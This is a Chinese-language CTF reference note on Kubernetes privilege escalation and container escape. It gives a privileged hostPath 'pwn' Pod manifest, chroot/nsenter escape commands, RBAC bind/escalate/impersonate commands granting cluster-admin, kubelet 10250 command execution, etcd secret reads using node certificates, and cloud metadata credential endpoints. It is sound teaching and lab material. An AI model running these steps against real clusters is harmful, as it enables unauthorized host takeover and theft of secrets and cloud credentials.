---
title: CTF Misc - Kubernetes 安全与容器逃逸
categories:
  - misc
topics:
  - Kubernetes
  - RBAC
  - 容器逃逸
  - ServiceAccount
  - kubelet
  - 云原生
signals:
  - k8s
  - serviceaccount
  - kubectl
  - containerd
  - pod
load_when: 题目在 K8s Pod/容器内，需要提权、横向或逃逸到宿主机。
---

# CTF Misc - Kubernetes 安全与容器逃逸

> **适用版本**: Kubernetes 1.24–1.33、containerd 1.6+、etcd 3.5+、K8s 1.24+ 的 TokenRequest 投影 token
> **最后更新**: 2026-12-14
> **覆盖**: SA token 形态（投影 vs Secret）、RBAC 枚举与 bind/escalate/impersonate 三种提权、create pods + hostPath 完整逃逸、特权容器/hostPID/capabilities、kubelet 10250 与 10255、etcd 2379 认证判定、Secrets/镜像、云元数据 IMDSv2
> **参考**: HackTricks Kubernetes、Kubernetes 官方文档、CDK、kubeletctl

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 容器内 `/var/run/secrets/kubernetes.io/serviceaccount/token` 存在（1.24+ 的投影卷）。
- 环境变量 `KUBERNETES_SERVICE_HOST` 与 `KUBERNETES_PORT`。
- 有 `kubectl`、`crictl`、`ctr`，或挂载了 `docker.sock`/`containerd.sock`。
- 主机名形如 `app-7d9f8c9b4d-x2k7p`，`/proc/1/cgroup` 含 `kubepods`。

### 5 分钟检查清单

```bash
env | grep -i kube
ls -la /var/run/secrets/kubernetes.io/serviceaccount/
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
kubectl auth can-i --list 2>/dev/null || \
  curl -sk -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" \
  https://kubernetes.default.svc/apis/authorization.k8s.io/v1/selfsubjectrulesreviews -X POST \
  -H 'Content-Type: application/json' -d '{"spec":{"namespace":"default"}}'
mount | grep -E "hostPath|/var/run"
capsh --print | grep -i sys_admin
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 挂载了 SA token 文件 | 可调 API Server，先做 SelfSubjectRulesReview |
| `pods/exec` 或 `pods/create` | 进别人的 Pod 或自建特权 Pod |
| stream 挂载了 `/`、`/var/lib/kubelet`、`/etc` | hostPath 直接读写宿主机 |
| `securityContext.privileged: true` | mount 宿主块设备 + chroot |
| `hostPID: true` | `nsenter -t 1` 进宿主命名空间 |
| 挂了 `docker.sock` | `docker run --privileged` 起新容器 |
| 能访问节点 10250 | kubelet exec（取决于鉴权） |
| 能访问 2379 | etcd 直读（取决于客户端证书） |

## 核心知识点

### 1. ServiceAccount token：投影卷与旧 Secret 的差别

| 形态 | 来源 | 是否过期 | 关键字段 | 适用版本 |
| --- | --- | --- | --- | --- |
| Secret 型 token | `kubectl get secret` 自动创建 | 否（长期） | `data.token`（base64） | ≤1.23 |
| 投影 token（投影卷） | `serviceAccountToken` volume | 是（`expirationSeconds`） | `aud`、`exp`、`iat`、`kubernetes.io` | 1.24+ |
| TokenRequest API | `kubectl create token` | 是（默认 1h，可调） | `audiences` | 1.20+ |

1.24（2022-05）起新建 SA 不再自动生成 Secret，token 以投影卷形式挂进容器，默认有效期 1 小时、自动轮转，`aud` 默认是 `https://kubernetes.default.svc`。因此老 writeup 里 `kubectl get secret sa-token -o yaml | base64 -d` 在新集群上取到的是空或不存在。

**为什么这么排**：按「集群版本时间线」排。第一行是 1.23 及以前的默认行为，第二行是 1.24 起的默认行为，第三行是测试/调试用的手动签发接口。相邻行的核心差异是「token 是否过期」与「audience 是否绑定」：Secret 型 token 永不过期且 audience 为空，偷到就能长期用；投影 token 的 `exp` 会在 1 小时后失效，做长链路利用时要留意时间窗；TokenRequest 可以指定 `--audience` 与 `--duration`，常用于跨 audience 的越权测试。取 token 的顺序也由此决定：先 `ls` 挂载目录（存在即投影模型），再 `cat token`，最后 `kubectl create token` 只有在有 `serviceaccounts/token` 权限时才可用。

### 2. RBAC 判定模型与三种提权原语

RBAC 的判定只看「谁（Subject）对什么资源（Resource）在哪个 namespace 做了什么动作（Verb）」，逃逸的关键是有没有能「改授权」的权限：

| 原语 | 所需权限 | 效果 | 典型用法 |
| --- | --- | --- | --- |
| `bind` | `rolebindings/create` + 已有目标 Role 的对应权限 | 把已有 ClusterRole 绑到自己 | 绑 `cluster-admin` 或 `admin` |
| `escalate` | `roles/escalate` | 创建/更新 Role 时写入自己原本没有的权限 | 造一个含 `secrets/get` 的 Role |
| `impersonate` | `users/impersonate`、`groups/impersonate`、`serviceaccounts/impersonate` | 以任意身份调 API | `--as=system:admin` 读所有 |
| `system:masters` | 组的隐式绑定 | 绕过 RBAC 直接全权 | 证书里带 `O=system:masters` |
| `pods/exec` | `pods/exec` | 进其他 Pod 的 shell | 横向到有 hostPath 的 Pod |
| `serviceaccounts/token` | `serviceaccounts/token` | 为任意 SA 签新 token | 拿 `cluster-admin` SA 的 token |

**为什么这么排**：按「从改授权到直接用权」排。前一行是「造权」，后一行是「用权」：`bind`/`escalate` 让你获得原本没有的权限，`impersonate` 让你跳过权限直接换成别人，`system:masters` 是证书层的后门（不需要任何 RBAC 规则），`pods/exec` 与 `serviceaccounts/token` 是拿到权限之后的具体动作。做题时的判据顺序也照这个排：先 `auth can-i --list` 看有没有 `bind`/`escalate`/`impersonate`（有则提权一步到位），没有再看 `pods/exec`、`pods/create`（横向或自建），最后才考虑节点侧（kubelet/etcd）。

`kubectl auth can-i --list` 输出的是「当前身份」的规则；`--as` 可以查别人，但需要 `impersonate` 权限本身。

### 3. create pods + hostPath：最通用的逃逸 YAML

有 `pods/create` 权限时，直接提交一个挂宿主根的 Pod：

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: pwn
  namespace: default
spec:
  hostPID: true
  hostNetwork: true
  containers:
    - name: c
      image: alpine:3.20
      command: ["/bin/sh", "-c", "sleep 3600"]
      securityContext:
        privileged: true
      volumeMounts:
        - name: hostroot
          mountPath: /host
  volumes:
    - name: hostroot
      hostPath:
        path: /
        type: Directory
```

```bash
kubectl apply -f pwn.yaml
kubectl exec -it pwn -- chroot /host /bin/sh -c 'cat /root/flag'
# 或 hostPID 下直接进宿主命名空间
kubectl exec -it pwn -- nsenter -t 1 -m -u -i -n -p -- /bin/sh
```

四个字段决定成败：`securityContext.privileged`（给全部 capability 与设备访问）、`volumes[].hostPath.path: /`（宿主根）、`hostPID`（能 nsenter 到 PID 1）、`hostNetwork`（直连节点网络与 10250）。若 namespace 打了 `pod-security.kubernetes.io/enforce: restricted`，前两个会被 admission 直接拒绝，此时换 `baseline` 允许的 `hostPath`（若策略只禁 privileged）或改打 `pods/exec` 进已有特权 Pod。

### 4. 特权容器、hostPID 与 capabilities

| 条件 | 可用的逃逸手法 | 依赖 |
| --- | --- | --- |
| `privileged: true` | `mount /dev/sdaX /mnt` + chroot | 能识别宿主块设备（`lsblk`） |
| `CAP_SYS_ADMIN` | `mount --bind / /mnt`、`unshare` | 非特权但保留该 cap |
| `hostPID: true` | `nsenter -t 1 -a` | 宿主 PID 命名空间可见 |
| `hostNetwork: true` | 直连 10250/2379/云元数据 | 节点网络 |
| `hostPath: /` | 读写 `/etc/shadow`、`/root/.ssh` | 路径可写 |
| `docker.sock` | `docker run -v /:/host --privileged` | Docker 守护进程 |
| `/run/containerd/containerd.sock` | `ctr -n k8s.io run --privileged` | containerd |

**为什么这么排**：按「所需权限从高到低」排。`privileged` 是唯一能直接拿到宿主设备的条件，其余都是在缺 privileged 时的替代：`CAP_SYS_ADMIN` 给 mount 但不给设备节点，所以只能 bind mount 已挂载的路径；`hostPID`/`hostNetwork` 本身不给文件系统权限，只给「看见宿主进程/网络」的能力，要与 `nsenter` 或网络攻击组合；`hostPath: /` 最朴素，只要路径存在就能读写，但受只读挂载与 SELinux/AppArmor 限制。最后两行是运行时层的旁路：挂到 socket 等于把容器的 root 换成节点的 root，但 1.24 之后节点默认 containerd，`docker.sock` 的题明显变少，看到 socket 先确认是 `docker` 还是 `containerd`。

### 5. kubelet API：10250 与 10255 的区别

| 端点 | 端口 | 默认鉴权 | 能做什么 |
| --- | --- | --- | --- |
| `/pods` | 10250 | 需 token/客户端证书 | 列 Pod 与容器 ID |
| `/run/<ns>/<pod>/<ctr>` | 10250 | 同上 | 在容器内执行命令（POST `cmd=`） |
| `/exec/<ns>/<pod>/<ctr>` | 10250 | 同上 | WebSocket exec |
| `/logs/<ns>/<pod>/<ctr>` | 10250 | 同上 | 读容器日志 |
| `/pods` | 10255 | 无（只读） | 列 Pod（历史端口，默认已关） |
| `/metrics` | 10255 | 无（只读） | 指标（历史端口） |

**为什么这么排**：按「鉴权要求从低到高」排：10255 无鉴权但只读，10250 可执行但必须带凭证。行内的顺序是「先看端口再选动作」：10255 能通说明节点故意暴露，直接列 Pod 拿名字；10250 能通但 `/pods` 返回 401，说明 `--anonymous-auth=false`，要去找节点上的 kubelet 客户端证书（`/var/lib/kubelet/pki/kubelet-client-current.pem`）或 SA token 的 `system:node` 身份。`/logs` 排在 `/exec` 之后，是因为日志常含 flag 但需要读权限，而 `/exec` 一步到位。

`/run` 与 `/exec` 不是一回事：`/run` 是同步执行一次命令并回显 stdout（HTTP POST，参数 `cmd=`），适合一次性 `cat /flag`；`/exec` 是 WebSocket 流式交互，需要 `Upgrade` 头与协议协商，适合拿交互 shell。10255 是 1.10 时代的只读端口，默认 `--read-only-port=0` 早已关闭，裸 `curl node:10255/pods` 只在故意开放的老集群上有效。

### 6. etcd 2379：先判认证再读

| 判定 | 命令 | 结果 |
| --- | --- | --- |
| 是否开客户端证书 | `curl -k https://node:2379/health` | 200 表示未强制 mTLS |
| 是否可读 | `etcdctl --endpoints=https://node:2379 get / --prefix --keys-only` | 有 key 列表即可读 |
| 读 Secret 原文 | `etcdctl get /registry/secrets/default/flag` | protobuf 里含 base64 值 |
| 认证失败特征 | `etcdserver: user name is empty` / `tls: certificate required` | 需客户端证书 |

kubeadm 默认开启 `--client-cert-auth` 与 peer 证书，此时 2379 需要 `/etc/kubernetes/pki/etcd/server.crt` 与 `server.key`；题里若能在节点上读到这对文件，同样可以 `--cert --key` 直读。若 2379 是明文 HTTP（`http://` 而非 `https://`），说明 `--cert-file` 为空，直接 `etcdctl --endpoints=http://node:2379` 即可。

**为什么这么排**：按「从探测到读取」的依赖顺序排。第一行只发 `/health`，不读数据，能判断是否 mTLS；第二行在未强制 mTLS 时列 key；第三行才是读具体 Secret。把「认证失败特征」放最后，是因为它的报错文本最容易被误判成「服务没起」：`tls: certificate required` 说明服务在跑只是要证书，而 `connection refused` 才是端口没开——两者处理方式完全相反，先看报错再决定是找证书还是换攻击面。

### 7. Secrets、镜像与云元数据

| 元数据源 | 请求方式 | 关键判据 |
| --- | --- | --- |
| GCP | `GET http://169.254.169.254/computeMetadata/v1/...` + `Metadata-Flavor: Google` | 无该头返回 403 |
| AWS IMDSv2 | 先 `PUT /latest/api/token` 取 token，再 `GET` 带 `X-aws-ec2-metadata-token` | 直接 GET 返回 401 |
| AWS IMDSv1 | 直接 `GET /latest/meta-data/iam/security-credentials/` | 新实例默认关闭 |
| Azure | `GET /metadata/identity/oauth2/token?api-version=2018-02-01&resource=...` + `Metadata: true` | 无该头返回 400 |
| 阿里云 | `GET http://100.100.100.200/latest/meta-data/` | 无特殊头 |

镜像层面：`kubectl get secret -o yaml` 解 base64 得到仓库凭据；有节点文件系统访问时，`/var/lib/kubelet/pods/*/volumes/` 下是挂载的 Secret 明文；镜像层里的 flag 用 `crictl images` + `crictl inspecti` 或 `docker save` 解包。

**为什么这么排**：按「云厂商探测顺序」排，因为 CTF 的 Pod 题多数落在某一家云上。GCP 排第一是因为它的头最简单（一个固定头）；AWS 第二且必须区分 IMDSv2 与 v1，直接 GET 失败时先试 `PUT` 拿 token 而不是放弃；Azure 与阿里云排后面是因为它们的端点与头都不同但同属「加一个头就通」。判据列统一写「缺什么头会怎样」，是因为在容器里最常见的失败不是网络不通而是漏头，看到 403/400 先补头再怀疑 NetworkPolicy。

### 8. 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/机制层（RBAC 判定模型、token 来源、PSP 与 PSA 语义）｜L2 实现/库层（kubectl、etcdctl、crictl、CDK 行为）｜L3 环境层（kubelet 启动参数、etcd 证书、IMDS 策略、运行时）｜L4 题型层（新集群还剩哪些面）。
- **L1｜RBAC 判定模型与 system:masters**：仍然成立。`auth can-i --list` 的授权链与 `system:masters` 的隐式绑定在 1.33 上未变；变的是 token 从哪来。
- **L1｜Secret 型 SA token 自动创建**：已失效。1.24（2022-05）起改为投影卷，老写法取不到内容。
- **L1｜PodSecurityPolicy**：已失效。1.25（2022-08）移除 PSP，改 `pod-security.kubernetes.io/enforce` 标签，restricted 一律拒 privileged/hostPath/hostPID。
- **L2｜privileged + mount 宿主分区**：条件可用。机制未变，但托管集群与 PSA restricted 默认拒绝，判据是清单里的 `securityContext.privileged`。
- **L2｜hostPID + nsenter**：仍然成立，且比 mount 更稳，不依赖块设备名。
- **L3｜kubelet 10250 匿名访问**：窗口收窄。`--anonymous-auth` 默认 false，10255 默认关闭，裸 curl 只对改过启动参数的环境成立。
- **L3｜etcd 2379 未授权读取**：窗口收窄。kubeadm 模板默认 `--client-cert-auth`，认证失败不等于路径不通，要区分 `certificate required` 与 `connection refused`。
- **L3｜云元数据**：条件可用。AWS 默认 IMDSv2，GCP 必须带头，脚本要写成「先探 v2 再回退」。
- **L3｜docker.sock 与 containerd**：窗口收窄。1.24 移除 dockershim，考点转到 `/run/containerd/containerd.sock` 与 `crictl`。
- **L4｜题型迁移**：窗口收窄。主流是 TokenRequest 加最小权限，考「用挂载 token 调 API 找越权」（`pods/exec`、`serviceaccounts/token`、`secrets/get`）。
- **验证**：`ls /var/run/secrets/kubernetes.io/serviceaccount/` 判断 token 模型，`kubectl auth can-i --list` 看真实权限，`kubectl get ns -o jsonpath=...` 查 pod-security 标签，三条都过再选路径。

## 攻击链与解题流程

### Step 1：确认身处 Pod 并定位 API Server

**前置条件**：拿到一个容器 shell；不确定是 Docker 还是 K8s。

**命令**：

```bash
ls -la /.dockerenv /run/.containerenv 2>/dev/null
cat /proc/1/cgroup | head -5
env | grep -i -E 'kube|service_host'
getent hosts kubernetes.default.svc
curl -sk https://kubernetes.default.svc/version | head -5
```

**预期输出**：`/proc/1/cgroup` 含 `kubepods`；环境里有 `KUBERNETES_SERVICE_HOST=10.96.0.1`；`/version` 返回 `"gitVersion": "v1.29.x"`。成功判据：能拿到 API Server 的版本且 SA 目录存在。

**失败分支**：
- 无 `kubepods`、也无 `*.sock` → 可能是纯 Docker 容器题，改看 `/var/run/docker.sock` 与宿主 `docker ps`。
- `getent hosts` 无结果 → DNS 被 NetworkPolicy 拦，直接试 `https://10.96.0.1` 或读 `/etc/hosts` 里的条目。
- `/version` 超时但 DNS 正常 → API Server 不从 Pod 网络暴露，改从节点侧（10250/2379）找面。

### Step 2：枚举 RBAC 与挂载面

**前置条件**：Step 1 确认是 K8s Pod 且 SA token 可读；需要知道「自己能做什么」。

**命令**：

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -sk -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  https://kubernetes.default.svc/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectRulesReview","spec":{"namespace":"default"}}'
mount | grep -E ' / |/etc|/var/lib|/var/run' | head
capsh --print | grep -i current
ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
```

**预期输出**：rules 列表里出现 `["create"] ["pods"]`、`["get"] ["secrets"]` 或空（无权限）；`mount` 显示 `hostPath` 挂载点；`capsh` 显示 `cap_sys_admin`。成功判据：至少命中一条高危规则或一个可写挂载。

**失败分支**：
- rules 为空但能 exec 其他 Pod → token 只绑到 `pods/exec`，直接走横向。
- `mount` 全是只读挂载 → hostPath 不可写，转 create pods（若有权限）或节点侧。
- 无 `kubectl` 且 curl 被拦 → 用 `/var/run/secrets/.../ca.crt` 与 `--cacert` 重试，确认不是证书问题。

### Step 3：按高危权限选提权路径

**前置条件**：Step 2 已列出规则；现在按「bind → escalate → impersonate → create pods → exec」顺序选。

**命令**：

```bash
# bind：把自己绑到 cluster-admin
kubectl create clusterrolebinding pwn --clusterrole=cluster-admin \
  --serviceaccount=default:default
# escalate：造一个含 secrets/get 的 Role
kubectl create role r --verb=get,list --resource=secrets -n kube-system
# impersonate：以 system:admin 身份读
kubectl get secrets -A --as=system:admin
# create pods：提交特权 Pod（见第 3 节 YAML）
kubectl apply -f pwn.yaml && kubectl exec -it pwn -- chroot /host /bin/sh
```

**预期输出**：`clusterrolebinding.rbac.authorization.k8s.io/pwn created`；`--as=system:admin` 返回全量 Secret；`kubectl exec` 进宿主 shell。成功判据：能在节点文件系统里 `ls /root`。

**失败分支**：
- `forbidden: attempt to grant extra privileges` → `bind` 被 RBAC 防提权点拦（缺目标 Role 的权限集），改用 `escalate` 或直接 `impersonate`。
- `pods "pwn" is forbidden: violates PodSecurity "restricted"` → namespace 有 PSA 标签，换 `baseline` 命名空间或改打 `pods/exec` 进已有特权 Pod。
- `impersonate` 报 `forbidden` → 只有 `users/impersonate` 而无 `groups/impersonate`，改用具体 SA 名。

### Step 4：节点侧（kubelet / etcd / 运行时）

**前置条件**：Step 3 拿到宿主文件系统或 `hostNetwork`；API 侧无更多路径。

**命令**：

```bash
# kubelet 10250：列 Pod 并执行
curl -k https://node:10250/pods -H "Authorization: Bearer $TOKEN"
curl -k -X POST https://node:10250/run/default/pwn/c -d 'cmd=id'
# etcd 2379：先判认证
curl -k https://node:2379/health
etcdctl --endpoints=https://node:2379 --cert /etc/kubernetes/pki/etcd/server.crt \
  --key /etc/kubernetes/pki/etcd/server.key get /registry/secrets/default/flag
# containerd socket
ctr -n k8s.io containers list
```

**预期输出**：`/pods` 返回 JSON 的 `items[]`；`/run` 回显命令结果；`etcdctl` 输出 protobuf（含 `flag` 的 base64）；`ctr` 列出容器 ID。成功判据：任一节点侧端点返回业务数据而非 401/403。

**失败分支**：
- 10250 返回 `Unauthorized` → `--anonymous-auth=false`，去节点找 `kubelet-client-current.pem` 或 `system:node` token。
- 10255 连接拒绝 → 只读端口已关（默认），不是网络问题。
- etcd 报 `tls: certificate required` → 需 mTLS，找 `server.crt/server.key` 或改走 2379 明文（若 `http://` 通）。

### Step 5：取 flag 并清理痕迹

**前置条件**：已进入宿主或读到 Secret；flag 可能在 `/root/flag`、Secret、云存储桶或镜像层。

**命令**：

```bash
cat /host/root/flag 2>/dev/null || cat /root/flag
kubectl get secret -A -o jsonpath='{range .items[*]}{.metadata.namespace}{"/"}{.metadata.name}{"\n"}{end}'
crictl ps -a | head; crictl inspecti <image> | head -40
# 清理自建对象
kubectl delete pod pwn --ignore-not-found; kubectl delete clusterrolebinding pwn --ignore-not-found
```

**预期输出**：flag 明文；Secret 列表含 `flag` 一类命名；`crictl inspecti` 的 `RepoDigests` 与层信息。成功判据：flag 与题目描述的主体（Pod/节点/云账户）一致。

**失败分支**：
- 节点上无 `/root/flag` → 查 `/var/lib/kubelet/pods/*/volumes/kubernetes.io~secret/` 与 `emptyDir`。
- Secret 全是 base64 但解出乱码 → 是 `kubernetes.io/tls` 类型，先 `kubectl get secret -o yaml` 看 `type`。
- 云存储桶需要凭据 → 回 Step 4 取 IMDS token（注意 IMDSv2 需先 PUT）。

## 常见变体与绕过

- **非特权但 `CAP_SYS_ADMIN`**：还能 mount，用 `mount --bind / /mnt` 或 `unshare -m`。
- **只读 rootfs**：写 `emptyDir`、`hostPath` 或 `/dev/shm`。
- **无 kubectl**：全用 curl 打 API（`/api`、`/apis` 先探版本）。
- **NetworkPolicy 拦出网**：走 DNS（53）或已允许的 443 到 API Server。
- **PSA restricted**：找未打标签的 namespace，或改打已有的特权 Pod（`pods/exec`）。
- **Runtime CVE**：`runc` 的 `/proc/self/exe` 覆盖类或多版本漏洞，先 `crictl version` 定版本。
- **Admission Controller 白名单**：镜像仓库白名单下用 `imagePullPolicy: IfNotPresent` 复用已有镜像。
- **节点只开 10250 无 token**：找 `/var/lib/kubelet/pki/` 下的证书，或用 `--as=system:node:<name>`。
- **etcd 只开 peer 端口**：2380 是 peer 通信，通常不带 client 认证，但只收集群内流量。

## 工具与脚本模板

- `kubectl` — 枚举与创建对象（`auth can-i`、`--as`）
- `curl` — 直连 API Server 与 kubelet
- `etcdctl` — 读写 etcd（带 `--cert/--key`）
- `crictl` — containerd 侧镜像与容器操作
- `ctr` — 直接驱动 containerd
- `nsenter` — 进入宿主命名空间
- `capsh` — 查看 capability
- `CDK` — 自动化容器逃逸探测
- `kubeletctl` — kubelet API 封装（`pods`、`exec`）
- `Peirates` — 交互式 K8s 提权
- `kube-hunter` — 集群攻击面扫描

```python
# 只读脚本：解析 SelfSubjectRulesReview 输出，按提权原语打分
import json
import sys

HIGH_RISK = {
    ('create', 'clusterrolebindings'): ('bind', 100),
    ('escalate', 'roles'): ('escalate', 95),
    ('impersonate', 'users'): ('impersonate', 90),
    ('impersonate', 'groups'): ('impersonate', 90),
    ('create', 'pods'): ('create-pod', 85),
    ('create', 'pods/exec'): ('exec', 80),
    ('get', 'secrets'): ('secret-read', 60),
    ('create', 'serviceaccounts/token'): ('sa-token', 80),
}

def score(rules):
    hits = []
    for rule in rules:
        verbs = set(rule.get('verbs') or [])
        for res in rule.get('resources') or []:
            for verb in verbs:
                key = (verb, res)
                if key in HIGH_RISK:
                    name, weight = HIGH_RISK[key]
                    hits.append((weight, name, verb, res))
    return sorted(hits, reverse=True)

if __name__ == '__main__':
    data = json.load(sys.stdin)
    rules = (data.get('status') or {}).get('resourceRules') or []
    for weight, name, verb, res in score(rules):
        print(f'{weight:3d}  {name:12s} {verb} {res}')
```

把 `curl .../selfsubjectrulesreviews` 的响应直接管道进来，即可得到「优先打哪条」的排序，脚本不写盘、不调 API。

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 用错 API 组 | 404 `the server could not find the requested resource` | 先 `/api`、`/apis` 探版本 |
| 证书校验失败 | `x509: certificate signed by unknown authority` | 用 SA 目录里的 `ca.crt`，或用 `-k` |
| 把 10255 当可执行端口 | 只读或连接拒绝 | 10255 只读且默认关闭，执行走 10250 |
| etcd 认证失败误判成不通 | `tls: certificate required` | 找 `server.crt/key` 加 `--cert/--key` |
| namespace 写错 | 404 | 读 `/var/run/secrets/.../namespace` |
| PSA 拦截 | `violates PodSecurity "restricted"` | 换 namespace 或降级到 `pods/exec` |
| 云元数据超时 | curl 无响应 | 先确认 NetworkPolicy，再按厂商补头（IMDSv2 先 PUT） |
| Secret 型 token 已不存在 | `Error from server (NotFound)` | 1.24+ 读挂载文件，不再读 Secret |

## 进阶方向

- RBAC 组合权限的自动化提权（`bind`+`escalate` 链）。
- Admission Controller 绕过（webhook 失败策略 `FailurePolicy=Ignore`）。
- 镜像供应链与签名（cosign、Kyverno 策略）。
- 运行时 CVE（runc、containerd、CRI-O）。
- 服务网格与 mTLS（Istio 的 SA 身份与策略）。

## 参考来源

- [HackTricks - Kubernetes](https://hacktricks.wiki/en/cloud/kubernetes/index.html) — 访问于 2026-12-14
- [Kubernetes 官方文档 - RBAC](https://kubernetes.io/docs/reference/access-authn-authz/rbac/) — 访问于 2026-12-14
- [Kubernetes 官方文档 - Service Account Token](https://kubernetes.io/docs/concepts/security/service-accounts/) — 访问于 2026-12-14
- [CDK 容器逃逸工具](https://github.com/cdk-team/CDK) — 访问于 2026-12-14
- [kubeletctl](https://github.com/cyberark/kubeletctl) — 访问于 2026-12-14
- [Peirates](https://github.com/inguardians/peirates) — 访问于 2026-12-14
- [Kubernetes Pod Security Admission](https://kubernetes.io/docs/concepts/security/pod-security-admission/) — 访问于 2026-12-14
